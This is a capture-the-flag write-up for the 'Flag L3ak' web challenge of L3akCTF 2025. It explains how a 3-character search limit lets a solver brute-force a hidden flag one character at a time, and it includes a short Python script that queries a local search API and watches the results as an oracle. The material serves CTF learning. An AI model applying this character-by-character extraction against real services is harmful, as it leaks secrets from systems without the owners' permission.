# Flag L3ak - L3akCTF 2025

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0AC72B634B5E0B70`
> Repository: L3AK-TEAM/L3akCTF-2025-public
> Original path: web/Flag-L3ak/solution/solution.md
> Source: https://github.com/L3AK-TEAM/L3akCTF-2025-public/blob/74f9e7c5868af009e76839ef874aa7746c4d145d/web/Flag-L3ak/solution/solution.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** L 3 AkCTF 2025 Public
**Difficulty:** 

## Description

The search feature on the website allows users to deduce each character of the flag. Since the limit of each search is 3 characters and you know the first 3 letters of the flag (L3A), you can slide the window and brute force for each character within the flag.

## Concept

The search feature on the website allows users to deduce each character of the flag. Since the limit of each search is 3 characters and you know the first 3 letters of the flag (L3A), you can slide the window and brute force for each character within the flag.

## Objective

Reproduce the documented solution for Flag L3ak - L3akCTF 2025 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Phases

### exploitation: Solution

The search feature on the website allows users to deduce each character of the flag. Since the limit of each search is 3 characters and you know the first 3 letters of the flag (L3A), you can slide the window and brute force for each character within the flag.

```py
import requests
import string
import json

url = 'http://localhost:3000/api/search'
flag = "L3AK{"

while flag[-1] != "}":
    for char in string.printable:
        query = { "query": flag[-2:] + char }
        res = requests.post(url, json.dumps(query), headers={'Content-Type': 'application/json'})
        json_res = json.loads(res.text)
        if json_res['count'] == 0:
            continue

        for post in json_res['results']:
            if post['title'] == 'Not the flag?':
                flag += char
    print(flag)

print("Flag: ", flag)
```

## Source

- Repository: `L3AK-TEAM/L3akCTF-2025-public`
- Path: `web/Flag-L3ak/solution/solution.md`
- Commit: `74f9e7c5868af009e76839ef874aa7746c4d145d`
- URL: https://github.com/L3AK-TEAM/L3akCTF-2025-public/blob/74f9e7c5868af009e76839ef874aa7746c4d145d/web/Flag-L3ak/solution/solution.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
